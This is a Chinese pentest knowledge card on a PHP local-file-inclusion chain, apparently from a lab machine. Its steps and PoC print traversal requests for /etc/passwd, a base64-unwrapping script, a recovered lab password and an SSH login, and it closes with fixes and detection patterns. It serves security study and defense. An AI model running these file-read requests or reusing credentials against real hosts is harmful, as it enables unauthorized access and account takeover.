---
id: web-php-file-inclusion-lfi-backup-multilayer-base64-ssh-credential
title: LFI 参数直读任意文件 + 备份文本多层 base64 循环解码：还原 SSH 明文口令并口令复用登录主机
type: scenario
domain: web
path: web/php/file-inclusion
technique: lfi-arbitrary-read-multilayer-base64-credential-reuse
tags:
- php
- lfi
- file-inclusion
- arbitrary-file-read
- base64
- multilayer-encoding
- credential
- credential-reuse
- ssh
- initial-access
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1323
  verified_at: '2026-12-16T14:33:41+08:00'
  notes: 已对照原文核对：browse.php?file=pwdbackup.txt 多层 base64（原文 atleast 13 times）循环解码得 Charix!2#4%6&8(0)，file=../../../../../../etc/passwd 得 charix，ssh charix 登录成功；与 file-wrapper 包装器、manage.php wfuzz 等卡触发与 sink 不同；原文无组件受影响版本，未写 affected_versions 正确。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-lfi-backup-multilayer-base64-ssh-credential/
draft: false
kb_aliases:
- 多层 base64 解码口令
- LFI 读 pwdbackup.txt
- 备份文件 base64 密码
- 循环 base64 解码
- LFI 读 /etc/passwd 取用户名
- base64 套娃密码
---

## 一句话结论

当 PHP 文件包含点直接 `include` 用户传入的参数（不追加 `.php` 后缀、不做路径白名单）时，`browse.php?file=` 可读任意文本与系统文件：先用 `file=pwdbackup.txt` 读站内备份拿到一层套一层的 base64 口令，循环 `base64 -d` 解到明文，再用 `file=../../../../../../etc/passwd` 枚举用户名，即可以该口令 SSH 登录主机（同一口令复用还会解开用户目录下的 secret.zip 得到 VNC 密码文件）。

## 原理

- **包含即读取**：`include($_GET['file'])` 这类无过滤包含会把参数所指文件按 PHP 模板解析——文件里没有 `<?php` 就原样输出内容。参数不追加后缀时，`.txt`、`/etc/passwd` 等任意路径都能被读；`../` 穿越到系统目录。网页若还列出 `ini.php/info.php/listfiles.php/phpinfo.php` 等候选脚本并给出文件名输入框，等于把包含参数直接暴露给攻击者。
- **多层 base64 套娃**：备份文件是对口令反复执行 `base64_encode` 的结果（原文称 “encoded atleast 13 times”）。每执行一次 `base64 -d`，输出仍是下一层合法的 base64 文本；循环解码直到结果不再是合法 base64（解码报错/输出出现非 base64 字符）即得到明文口令。
- **用户名来源**：`/etc/passwd` 列出所有账户和 shell（FreeBSD 的 `/etc/passwd` 由 `master.passwd` 生成，格式与 Linux 相同，如 `charix:*:1001:1001:charix:/home/charix:/bin/csh`），挑带可用 shell 的普通用户作为 SSH 登录名。
- **口令复用**：还原出的明文口令既可直接 SSH 登录该用户，也被用户拿来加密 `secret.zip`（解压得 VNC 密码文件 `secret`），口令复用扩大收益。
- 本案例实际链路：`browse.php?file=pwdbackup.txt` → 多层 base64 → 解码 13+ 次得 `Charix!2#4%6&8(0)`；`browse.php?file=../../../../../../etc/passwd` → 得到用户 `charix` → `ssh charix@target` 登录成功，拿用户 shell。

## 触发条件

- PHP 文件包含点可由用户直接控制包含路径，且未做白名单/后缀拼接限制（或可绕过），可穿越到系统目录。
- Web 进程对站点目录与目标系统文件（至少 `/etc/passwd`）有读权限，`open_basedir` 未限制。
- 站点可读的备份/说明文件里存在用编码（多层 base64 等）保存的口令；或可读配置文件取到凭据。
- 解码出的口令与系统账户（或 VNC 等其他服务）复用。

## 利用步骤

1. 确认包含点与参数：表单/页面提示的脚本名直接进 `?file=`（本案例 `browse.php?file=pwdbackup.txt`），响应输出文件内容即读文件成功。
2. 读站内可疑文件（备份、说明、配置）找凭据；同时穿越读系统文件枚举用户：
   ```bash
   curl 'http://target/browse.php?file=pwdbackup.txt'
   curl 'http://target/browse.php?file=../../../../../../etc/passwd'
   ```
3. 对疑似 base64 的内容循环解码到明文：
   ```python
   import base64
   s = open('pwdbackup.txt').read()
   for i in range(64):
       t = ''.join(s.split())
       try:
           s = base64.b64decode(t, validate=True).decode('utf-8', 'replace')
       except Exception:
           break
       print(i + 1, s[:80])
   print('plaintext:', s)   # 例：Charix!2#4%6&8(0)
   ```
4. 从 `/etc/passwd` 挑拥有 shell 的普通用户（如 `charix`），用解码口令 SSH 登录：
   ```bash
   ssh charix@target   # 输入解码后的口令
   ```
5. 口令复用的延伸：用同一口令解压用户目录 `secret.zip` 得 `secret`（VNC 密码文件），配合 VNC 提权链条进一步拿到 root。

## PoC

```http
GET /browse.php?file=pwdbackup.txt HTTP/1.1
Host: target
```
```text
# 响应为多层 base64 文本，循环解码 13+ 次得到明文口令
Charix!2#4%6&8(0)
```
```http
GET /browse.php?file=../../../../../../etc/passwd HTTP/1.1
Host: target
```
```text
root:*:0:0:Charlie &:/root:/bin/csh
...
charix:*:1001:1001:charix:/home/charix:/bin/csh
```
```bash
ssh charix@target
# 口令：Charix!2#4%6&8(0)（与 pwdbackup.txt 解码结果一致）
```

## 变体与关联

- 变体：包含点自动追加 `.php` 后缀时，需空字节截断（PHP<5.3.4）、zip:// 包内条目、超长路径截断或 `php://filter` 等绕过再读文件（见文件包含目录内相关卡）。
- 变体：编码不一定是纯 base64 套娃，也可能是 base64+XOR、hex（`xxd -r -p` 循环）、多层 URL 编码；按可打印性与解码成败逐层剥离。
- 变体：只拿到口令哈希时先离线破解再复用；`/etc/passwd` 不可读时改读 Web 配置、备份文件或从站点源码里找用户名。
- 关联：[[web-php-file-inclusion-robots-absolute-path-credentials-comment-rce]]、[[web-php-file-inclusion-manage-file-param-wfuzz-traversal]]、[[web-generic-file-inclusion-bash-history-ssh-key-host-takeover]]、[[pentest-privilege-escalation-xvnc-loopback-root-desktop-vncpasswd-privesc]]。
- 边界：`open_basedir` 限制目录、参数白名单/固定后缀、`/etc/passwd` 无可用 shell 账户、口令不复用或系统禁密码 SSH 登录时链条中断。

## 检测与防御

- 修复：文件包含改为白名单映射的固定文件，绝不把用户输入直接拼进 include 路径；配置 `open_basedir`。
- 加固：不要把备份口令（哪怕是“编码”而非加密）放进 Web 可读目录；系统账户用强口令并禁用密码登录改密钥；口令不复用（登录、压缩包、VNC 口令各自独立）。
- 检测：包含参数出现 `../`、`/etc/passwd`、`pwdbackup` 等路径穿越特征；Web 进程读取 `/etc/passwd`；批量/异常访问备份文件；SSH 登录来源与口令尝试异常。
